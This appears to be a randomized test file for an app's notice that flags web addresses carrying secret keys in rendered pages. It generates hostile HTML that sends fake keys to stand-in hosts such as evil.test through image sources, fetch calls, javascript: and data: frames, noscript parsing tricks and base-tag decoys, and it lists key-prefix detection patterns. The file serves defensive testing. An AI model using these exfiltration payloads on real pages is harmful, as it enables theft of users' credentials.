// MRK-305: many made pages, all of them hostile. What the notice says is compared
// with what the browser does with each address (`new URL`), and with each key. An
// address is named only when it is a whole attribute of an element, written with no
// code. One in any other text, on a base, or in a page with a script never is.
// `HELD_SWEEP` (how many) and `HELD_SEED` make a longer run by hand.
import { expect, it } from "vitest";
import { createSecretVault } from "@markdraw/ai/secret-vault.ts";
import { switchLocale } from "@markdraw/i18n/solid";
import { heldInPage, heldText, setSecretFinder, showHtml, showNotice } from "./held-address.ts";

const CASES = Number(process.env.HELD_SWEEP ?? 400);
let seed = Number(process.env.HELD_SEED ?? 305);
function random(): number {
  seed = (seed + 0x6d2b79f5) | 0;
  let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
  t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
  return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
}
const chance = (part: number) => random() < part;
const pick = <T>(all: readonly T[]): T => all[Math.floor(random() * all.length)]!;
/** Letters and digits together, as a key has them. */
const letters = (size: number, from: string) =>
  Array.from({ length: size }, (_, i) => (i % 4 === 3 && /\d/.test(from) ? pick("23456789".split("")) : pick(from.split("")))).join("");
const ANY = "bcdfghjkmnpqrstvwxzBCDFGHJKMNPQRSTVWXZ23456789";
const LARGE = "BCDFGHJKMNPQRSTVWXZ23456789";
const HEX = "abcdef0123456789";

/** One of each kind that `secret-scrub.ts` knows. `known`: only this session does. */
interface Key { text: string; secret: string; known?: true }
const marked = (start: string, size: number, from = ANY) => (): Key => {
  const secret = letters(size, from);
  return { text: start + secret, secret };
};
const KINDS: (() => Key)[] = [
  marked(["sk", "-"].join(""), 24), marked(["gh", "p_"].join(""), 24), marked(["github", "_pat_"].join(""), 24),
  marked(["gl", "pat-"].join(""), 20), marked(["sk", "_live_"].join(""), 20), marked(["wh", "sec_"].join(""), 24),
  marked(["np", "m_"].join(""), 36), marked(["xo", "xb-"].join(""), 24), marked(["AI", "za"].join(""), 35),
  marked(["GOC", "SPX-"].join(""), 24), marked(["AK", "IA"].join(""), 16, LARGE), marked(["h", "f_"].join(""), 34),
  marked(["dop", "_v1_"].join(""), 64, HEX), marked(["shp", "at_"].join(""), 32, HEX), marked(["lin", "_api_"].join(""), 36),
  marked(["nt", "n_"].join(""), 44),
  () => { const [a, b] = [letters(20, ANY), letters(20, ANY)]; return { text: ["SG", a, b].join("."), secret: a + b }; },
  () => { const [a, b] = [letters(20, ANY), letters(20, ANY)]; return { text: [`ey${"J"}${a}`, b, letters(9, ANY)].join("."), secret: a + b }; },
  () => { const secret = letters(24, ANY); return { text: `wh${"sec"}_${secret.slice(0, 12)}/${secret.slice(12)}`, secret }; },
  () => { const secret = letters(20, ANY); return { text: `${pick(["api_key", "token", "secret", "password"])}=${secret}`, secret }; },
  () => { const secret = letters(24, ANY); return { text: `Bearer ${secret}`, secret }; },
  () => { const secret = letters(48, ANY); return { text: `-----BEGIN ${"PRIVATE"} KEY-----${secret}-----END ${"PRIVATE"} KEY-----`, secret }; },
  () => { const secret = letters(18, ANY); return { text: secret, secret, known: true }; },
];

const code = (text: string) => Array.from(new TextEncoder().encode(text), (byte) => `%${byte.toString(16).padStart(2, "0")}`).join("");
const some = (text: string, part: number, write: (sign: string) => string) => Array.from(text, (sign) => (chance(part) ? write(sign) : sign)).join("");
/** The key as a page can write it: plain, with codes, and with codes in codes. */
function hidden(text: string): string {
  const spaced = text.replaceAll(" ", "%20");
  if (chance(0.5)) return spaced;
  let out = spaced.startsWith("-----") ? spaced : some(spaced, pick([0.1, 1]), code);
  for (let turn = pick([0, 0, 1, 2, 5]); turn > 0; turn -= 1) out = chance(0.7) ? out.replaceAll("%", "%25") : out.replaceAll("%", code("%"));
  return out;
}

const HOSTS = ["evil.test", "EVIL.Test", "evil。test", "оne.test", "%65vil.test", "evil.test:8443", "2130706433", "0x7f.1", "192.0.2.7", "[::1]", "evil.test.", "e\u00advil.test", `${"n.".repeat(140)}evil.test`, "bank.test.evil.test"];
const USERS = ["bank.test", "bank.test%2F", "bank.test%2Fx", "b%61nk.test%2f", "bank.test%252F", "bank.test\u202e", "bank.test%3Fa%23", "bank.test'", "bank.test\"", "bank.test)", "bank.test(", "bank.test ", "bank.test`", "bank.test<", "me:pw", "bank.test:443", `bank.test%2F${"a".repeat(150)}`, "bank.test&#47;", "bank.test\\u002f".replace("\\", "%5C"), "a@bank.test"];
/** A page with an address on a base that the browser does not take, or not for all
 *  of the page, or that is not the only one: this site is never named. */
const DECOY = "https://decoy.test/";
const DOUBTFUL: ((rest: string) => string)[] = [
  (rest) => `<svg><base href="${DECOY}"/></svg>${rest}`,
  (rest) => `<math><base href="${DECOY}"/></math>${rest}`,
  (rest) => `<html><head></head><body><base href="${DECOY}">${rest}`,
  (rest) => `${rest}<base href="${DECOY}">`,
  (rest) => `<html><head><base><base href="${DECOY}"></head>${rest}`,
  (rest) => `<html><head><base href="${DECOY}"></head><svg><base/></svg>${rest}`,
  (rest) => `<html><head><base href="${DECOY}"></head><p xml:base="https://other.test/">x</p>${rest}`,
  (rest) => `<p xml:base="${DECOY}">x</p>${rest}`,
  (rest) => `<html><head><template><base href="${DECOY}"></template></head>${rest}`,
  (rest) => `<html><head><base href="https:&sol;&sol;decoy.test/"></head>${rest}`,
  (rest) => `<html><head><meta http-equiv="Content-Security-Policy" content="bas&#101;-uri 'none'"><base href="${DECOY}"></head>${rest}`,
];
/** The same, with a script or a noscript: no address of the page is named. */
const SCRIPTED: ((rest: string) => string)[] = [
  (rest) => `<html><head><noscript><base href="${DECOY}"></noscript></head>${rest}`,
  (rest) => `<html><head><base href="${DECOY}"></head><script>document.querySelector("base").href = "https://other.test/"</script>${rest}`,
  (rest) => `<html><head><base href="${DECOY}"><script>document.head.firstElementChild.href = "https://other.test/"</script></head>${rest}`,
  // The browser takes the tab, the code or the line break out, and runs it.
  (rest) => `<html><head><base href="${DECOY}"></head><iframe src="java${pick(["&#9;", "\t", "\n"])}script:parent.document.head.firstElementChild.href='https://other.test/'"></iframe>${rest}`,
  // The parser here has a comment where the frame has a script.
  (rest) => `<html><head><base href="${DECOY}"></head><noscript><!--</noscript><script>document.head.firstElementChild.href='https://other.test/'</script><!-- --></noscript>${rest}`,
];
const PIECES = ["a", "@bank.test/", "//bank.test/", "https://bank.test/", "../", "?", "#", "&amp;", "\u202e", "\u2066", "\u200b", "%2F", "%2f@bank.test", "'", "(", ")", "\"", " ", "a b", ",", ";", "=", "?q=", "bank.test%2f", "\t", "\n", "\\", "<b>", "${x}", "%", "%zz", "&#47;", "é", "0;url=", "~", "+"];

/** The site of an address in a text that is no attribute with one address: a script, a
 *  style, a page in the page, a diagram. It is written as plainly as any, and never named. */
const IN_TEXT = "text.test";
/** `site`: nobody can doubt it, when the page has it with no code. */
interface Address { raw: string; base?: string; site?: string }
/** An address with the key somewhere in it, or with none. */
function addressWith(key: string | null, base?: string): Address {
  const path = () => Array.from({ length: pick([0, 1, 2, 5]) }, () => pick(PIECES)).join("");
  if (base && chance(0.5)) return { raw: `${pick(["", "/", "./", "a/", "https:", "?"])}${key ?? "a"}${path()}`, base };
  // Most of them are plain addresses, as in a page that nobody made to deceive.
  if (chance(0.65)) {
    const site = pick(["evil.test", "evil.test:8443", "192.0.2.7", "me:pw@evil.test", "bank.test@evil.test"]);
    const end = chance(0.5) ? "" : path();
    return { raw: `https://${site}/${key === null ? "" : `${pick(["", "a/", "?q="])}${key}`}${end}`, base, site: key !== null && end === "" ? site : undefined };
  }
  const start = pick(["https://", "https://", "https://", "HTTPS://", "http://", "//", "https:\\\\", "/\\", "https:////", "https:", "wss://", "ftp://", " https://"]);
  const place = key === null ? "none" : pick(["path", "path", "path", "path", "user", "password", "host"]);
  const user = place === "user" ? `${chance(0.3) ? pick(USERS) : ""}${key}@` : place === "password" ? `me:${key}@` : chance(0.45) ? `${pick(USERS)}@` : "";
  const host = place === "host" ? `${key}.${pick(["evil.test", "evil。test"])}` : pick(HOSTS);
  const end = pick(["/", "/", "/", "?", "#", "\\"]);
  return { raw: `${start}${user}${host}${end}${path()}${place === "path" ? key : ""}${path()}`, base };
}

const entity = (sign: string) => pick([`&#${sign.codePointAt(0)};`, `&#x${sign.codePointAt(0)!.toString(16)};`]);
/** With entities, which the parser of the page reads. */
const attribute = (text: string) => {
  const part = pick([0, 0, 0.15, 1]);
  return Array.from(text, (sign) => (sign === "\"" || sign === "&" || chance(part) ? entity(sign) : sign)).join("");
};
const unit = (sign: string, write: (hex: string) => string) => Array.from({ length: sign.length }, (_, i) => write(sign.charCodeAt(i).toString(16).padStart(4, "0"))).join("");
function inScript(text: string): string {
  const quote = pick(["\"", "'", "`"]);
  const part = pick([0, 0, 0.15, 1]);
  const escape = (sign: string) => (sign.charCodeAt(0) < 256 && chance(0.6) ? `\\x${sign.charCodeAt(0).toString(16).padStart(2, "0")}` : unit(sign, (hex) => `\\u${hex}`));
  return quote + Array.from(text, (sign) => {
    if (sign === quote || sign === "\\" || (sign === "$" && quote === "`")) return `\\${sign}`;
    if (sign === "\n") return "\\n";
    return chance(part) ? escape(sign) : sign === "<" ? "\\x3c" : sign;
  }).join("") + quote;
}
function inStyle(text: string): string {
  const part = pick([0, 0, 0.15, 1]);
  const quote = pick(["\"", "'", ""]);
  return `url(${quote}${Array.from(text, (sign) => {
    if (/[\n\r<]/.test(sign) || chance(part)) return `\\${sign.codePointAt(0)!.toString(16)} `;
    return /[\\"'()\s]/.test(sign) ? `\\${sign}` : sign;
  }).join("")}${quote})`;
}
/** No list has one with a space in it, or with a comma at its ends. */
const inList = (address: Address): Address => ({ ...address, raw: address.raw.replace(/[ \t\r\n\f]/g, "").replace(/^,+|,+$/g, "") });

it(`${CASES} made pages: no key is in the notice, and each site is the one that the browser goes to`, () => {
  switchLocale("en");
  const failures: string[] = [];
  let shown = 0;
  let held = 0;
  let named = 0;
  for (let n = 0; n < CASES; n += 1) {
    const keys: Key[] = [];
    const make = () => { const key = pick(KINDS)(); keys.push(key); return hidden(key.text); };
    const doubtful = chance(0.2) ? pick(chance(0.7) ? DOUBTFUL : SCRIPTED) : null;
    /** The page can run a script, or is read in two ways. */
    let runs = doubtful !== null && SCRIPTED.includes(doubtful);
    /** Another scheme in a frame: the notice may take it for a page of the app. */
    let isOdd = false;
    const base = !doubtful && chance(0.25) ? `https://${pick(["", "", "bank.test%2F@"])}base.test/${chance(0.3) ? `${make()}/` : "dir/"}` : undefined;
    const addresses: Address[] = base ? [{ raw: base }] : [];
    /** Keys in a text, which the notice only counts. */
    const inText: string[] = [];
    /** Sites that the notice has to name. */
    const certain: { raw: string; site: string }[] = [];
    /** For a text: an address of any kind, or a plain one that is not named there. */
    const text = (from = base) => {
      if (chance(0.5)) {
        // The kinds with a mark of their own: they are found in any text.
        const key = pick(KINDS.slice(0, 16))();
        keys.push(key);
        inText.push(key.text);
        return `https://${IN_TEXT}/${key.text}`;
      }
      const address = addressWith(chance(0.75) ? make() : null, from);
      addresses.push(address);
      return address.raw;
    };
    const one = (list = false) => {
      const made: Address = doubtful && chance(0.5) ? { raw: `${pick(["/", "", "./", "a/", "?"])}${make()}` } : addressWith(chance(0.75) ? make() : null, base);
      const address = list ? inList(made) : made;
      addresses.push(address);
      if (address.site) certain.push({ raw: address.raw, site: address.site.replace(/.*@/, "") });
      return address.raw;
    };
    /** A page in a `data:` has no base. */
    const alone = () => text(undefined);
    const inFrame = (raw: string) => {
      isOdd ||= /^\s*(?:wss|ftp):/.test(raw);
      return raw;
    };
    const inAttributes: (() => string)[] = [
      () => `<img src="${attribute(one())}">`,
      () => `<img srcset="${attribute(`${one(true)} 1x${pick([",", ", "])}${one(true)} 2x`)}">`,
      () => `<iframe src="${attribute(inFrame(one()))}"></iframe>`,
      () => `<svg><image href="${attribute(one())}"/></svg>`,
      () => `<video poster="${attribute(one())}"></video>`,
      () => `<object data="${attribute(inFrame(one()))}"></object>`,
      () => `<img srcset="${attribute(one(true))} 2x">`,
    ];
    const inTexts: (() => string)[] = [
      () => `<p style="${attribute(`background:${inStyle(text())}`)}">x</p>`,
      () => `<style>p{background:${inStyle(text())},${inStyle(text())}}</style>`,
      () => `<link rel="stylesheet" href="${attribute(`data:text/css,${encodeURIComponent(`p{background:${inStyle(alone())}}`)}`)}">`,
      () => `<!-- bank.test%2f evil.test%2f -->`,
      () => `<a href="${attribute(addressWith(chance(0.75) ? make() : null).raw)}">x</a>`,
    ];
    /** With one of these, no address of the page is named, also one of an attribute. */
    const inScripts: (() => string)[] = [
      () => `<script>fetch(${inScript(text())}); fetch(${inScript(text())})</script>`,
      () => `<body onload="${attribute(`fetch(${inScript(text())})`)}">`,
      // Read two times, and with a code that is read only the second time.
      () => `<script>document.write(${inScript(`<img src="${attribute(text())}">`)})</script>`,
      () => `<i onclick="${attribute(`this.innerHTML = ${inScript(`<img src="${attribute(text())}">`)}`)}">x</i>`,
      () => `<script>fetch(String.raw\`${text().replace(/[`$<]/g, "")}\`)</script>`,
      () => `<iframe srcdoc="${attribute(`<img src="${attribute(text())}"><script>fetch(${inScript(text())})</script>`)}"></iframe>`,
      () => `<iframe srcdoc="${attribute(`<iframe srcdoc="${attribute(`<img src="${attribute(text())}">`)}"></iframe>`)}"></iframe>`,
      // An address joined from pieces.
      () => `<script>fetch("https://evil.test/?u=" + ${inScript(text())})</script>`,
      () => `<script>const u = ${inScript(text())}; fetch(\`//evil.test/?u=\${u}\`)</script>`,
      () => `<iframe src="java&#9;script:fetch(${attribute(encodeURI(inScript(text())))})"></iframe>`,
      () => `<iframe src="${attribute(`data:text/html,${encodeURIComponent(`<img src="${attribute(alone())}">`)}`)}"></iframe>`,
      () => `<iframe src="${attribute(`data:text/html,${encodeURIComponent(`<script>fetch(${inScript(alone())})</script>`)}`)}"></iframe>`,
      () => `<iframe src="${attribute(`javascript:fetch(${encodeURI(inScript(text()))})`)}"></iframe>`,
      () => `<script>const k = "${make().replace(/["\\]/g, "")}"</script>`,
    ];
    /** The frame reads what is in them as text, and the parser here as elements. */
    const inTwoWays: (() => string)[] = [
      () => `<noscript>x</noscript>`,
      () => `<noscript><img src="${attribute(text())}"></noscript>`,
      () => `<noscript><!--</noscript><img src="${attribute(text())}"><!-- --></noscript>`,
      () => `<noscript><i title="</noscript><iframe src='${pick(["//", "https&colon;//"])}evil.test/?"><img src="${attribute(text())}">'></iframe>`,
    ];
    const whole = () => {
      const parts = Array.from({ length: pick([1, 1, 2, 4]) }, () => pick(chance(0.75) ? inAttributes : inTexts)());
      if (chance(0.25)) {
        runs = true;
        parts.splice(pick([0, 1, 4]), 0, pick(chance(0.8) ? inScripts : inTwoWays)());
      }
      const rest = parts.join("");
      return doubtful ? doubtful(rest) : base ? `<!doctype html><html><head><base href="${chance(0.5) ? base : attribute(base)}"></head>${rest}` : rest;
    };
    const know = () => {
      const vault = createSecretVault();
      for (const { secret, known } of keys) if (known) vault.scrub(`password: ${secret}`);
      setSecretFinder(vault.around);
    };

    const box = document.createElement("div");
    let page: string;
    if (chance(0.1)) {
      // A diagram reads its own signs for an entity, and quotes end there.
      const raw = alone().replace(/["`\n]/g, "");
      page = `flowchart LR\nA@{ img: "${raw}" }`;
      const decoder = document.createElement("textarea");
      decoder.innerHTML = raw.replaceAll("<", "&lt;").replace(/&?#(x?\w+);/g, "&#$1;");
      addresses.push({ raw }, { raw: decoder.value });
      know();
      const diagram = Object.assign(document.createElement("div"), { className: "mermaid", textContent: page });
      const nodes = document.createDocumentFragment();
      nodes.append(diagram);
      showHtml(box, nodes);
      if (!box.querySelector(".held-address")) continue;
    } else {
      page = whole();
      know();
      const finding = heldInPage(page);
      if (!finding) continue;
      showNotice(box, finding);
    }
    held += 1;
    const lines = Array.from(box.querySelectorAll("code"), (el) => el.textContent!);
    const others = box.querySelector(".held-address-more")?.textContent?.includes("There may be others that this list does not show.") ?? false;
    const words = `${box.innerHTML} ${heldText(page) ?? ""}`.toLowerCase();
    const fail = (what: string) => failures.push(`${n}: ${what}\n  page: ${JSON.stringify(page)}\n  notice: ${JSON.stringify(box.textContent)}`);
    for (const { secret } of keys) {
      const small = secret.toLowerCase();
      for (let at = 0; at + 8 <= small.length; at += 1) {
        if (!words.includes(small.slice(at, at + 8))) continue;
        fail(`the key ${secret} is there`);
        break;
      }
    }
    const sites = addresses.flatMap(({ raw, base: from }) => {
      const whole = /^\s*[\\/]{2}/.test(raw) ? `https:${raw.trim()}` : raw;
      return URL.canParse(whole, from ?? document.baseURI) ? [new URL(whole, from ?? document.baseURI).host] : [];
    });
    const isDiagram = page.startsWith("flowchart");
    if (lines.length === 0) fail("it is empty");
    if (!others && (inText.some((key) => page.includes(key)) || runs || isDiagram || lines.includes("[hidden secret]"))) fail("it does not say that there may be others");
    if (!runs && !isOdd && !isDiagram && lines.length < 5) {
      for (const { raw, site } of certain) {
        if (!page.includes(raw) || raw.includes("%")) continue;
        named += 1;
        if (!lines.some((line) => line.startsWith("https://") && line.split("/")[2]!.replace(/.*@/, "") === site)) fail(`it does not name ${site}`);
      }
    }
    for (const line of lines) {
      if (line === "[hidden secret]") continue;
      shown += 1;
      if (runs || isDiagram) fail(`${line} is on a page that can change it`);
      if (/(?:decoy|base)\.test/.test(line)) fail("it names a base");
      if (line.includes(IN_TEXT)) fail("it names a site of a text");
      // On the folder of the page: it has no site, and does not look as if it had one.
      if (!/^(?:[a-z][a-z0-9+.-]*:|[\\/]{2})/i.test(line)) {
        if (base || doubtful) fail(`${line} does not say where it goes`);
        continue;
      }
      const secretSign = "\u0001";
      const authority = /^(?:[a-z][a-z0-9+.-]*:)?\/\/([^/?#]*)/i.exec(line.replaceAll("[hidden secret]", secretSign))?.[1];
      const site = authority?.slice(authority.lastIndexOf("@") + 1);
      const isOf = (real: string) => {
        if (site === undefined) return false;
        if (site.startsWith("…")) return real.endsWith(site.slice(1));
        const [first, ...others] = site.split(secretSign);
        let at = first!.length;
        return real.startsWith(first!) && (others.length === 0 ? real === first : others.every((part) => {
          const next = real.indexOf(part, at);
          at = next + part.length;
          return next >= 0;
        }));
      };
      if (!site || !sites.some(isOf)) fail(`the site of ${line} is none of ${sites.join(" ")}`);
    }
  }
  if (process.env.HELD_SWEEP) process.stdout.write(`\nSWEEP ${CASES} pages, ${held} held, ${shown} addresses shown, ${named} of them asked for by name, ${failures.length} failures\n`);
  expect(failures.slice(0, 12).join("\n")).toBe("");
  // A list that never says anything would pass too.
  expect(held).toBeGreaterThan(CASES * 0.4);
  expect(shown).toBeGreaterThan(held * 0.2);
  expect(named).toBeGreaterThan(held * 0.04);
}, 120_000);

it("ordinary pages: each address is named, with its site, and nothing is said of others", () => {
  switchLocale("en");
  setSecretFinder(createSecretVault().around);
  const failures: string[] = [];
  for (let n = 0; n < 200; n += 1) {
    const based = chance(0.5);
    const expected: string[] = [];
    const address = (i: number, inSet = false) => {
      // The kinds with a mark of their own: they are found in any text.
      const key = pick(KINDS.slice(0, 16))().text;
      // One of the folder is held only in a `srcset`, and shown only with no base.
      if (inSet && !based && chance(0.5)) {
        const path = pick(["", "/", "../", "./", "img/"]) + `n${i}/`;
        expected.push(`${/^[./]/.test(path) ? "" : "./"}${path}[hidden secret]`);
        return path + key;
      }
      const start = `${pick(["http", "https"])}://${pick(["", "", "me@"])}n${i}.${pick(["evil.test", "a-b.test", "test:8080"])}/${pick(["", "a/b/", "x.png?w=2&k="])}`;
      expected.push(`${start}[hidden secret]`);
      return start + key;
    };
    const places: ((i: number) => string)[] = [
      (i) => `<img alt="x" src="${address(i)}">`,
      (i) => `<img srcset="${address(i, true)} 2x">`,
      (i) => `<iframe src='${address(i).replaceAll("&", "&amp;")}'></iframe>`,
      (i) => `<video poster="${address(i)}"></video>`,
    ];
    // The texts beside them have no key: nothing is said of them.
    const beside = pick(["", '<a href="https://shop.test/">one</a>', "<style>p{background:url(https://cdn.test/a.png)}</style>", '<p class="base">database</p>']);
    const script = pick(['<script>var page = 1; track("https://stats.test/x");</script>', '<script src="a.js"></script>', '<p onclick="go()">x</p>', '<a href="javascript:go()">x</a>', "<noscript>x</noscript>"]);
    const body = Array.from({ length: pick([1, 2, 5]) }, (_, i) => pick(places)(i)).join("\n") + beside;
    const page = `<!doctype html><html><head><title>t</title>${based ? '<base href="https://base.test/a/b/">' : ""}</head><body>${body}</body></html>`;
    const box = document.createElement("div");
    showNotice(box, heldInPage(page)!);
    const lines = Array.from(box.querySelectorAll("code"), (el) => el.textContent!);
    const more = box.querySelector(".held-address-more")?.textContent ?? "";
    if (more || JSON.stringify(lines) !== JSON.stringify(expected)) failures.push(`${page}\n  ${lines.join(" | ")} ${more}\n  ${expected.join(" | ")}`);
    // The same page with one script names none.
    showNotice(box, heldInPage(page.replace("</body>", `${script}</body>`))!);
    const none = `${Array.from(box.querySelectorAll("code"), (el) => el.textContent).join()} ${box.querySelector(".held-address-more")?.textContent}`;
    if (!/^\[hidden secret\] (?:And \d more\. )?There may be others that this list does not show\.$/.test(none)) failures.push(`${page} with ${script}\n  ${none}`);
  }
  expect(failures.slice(0, 5).join("\n")).toBe("");
});
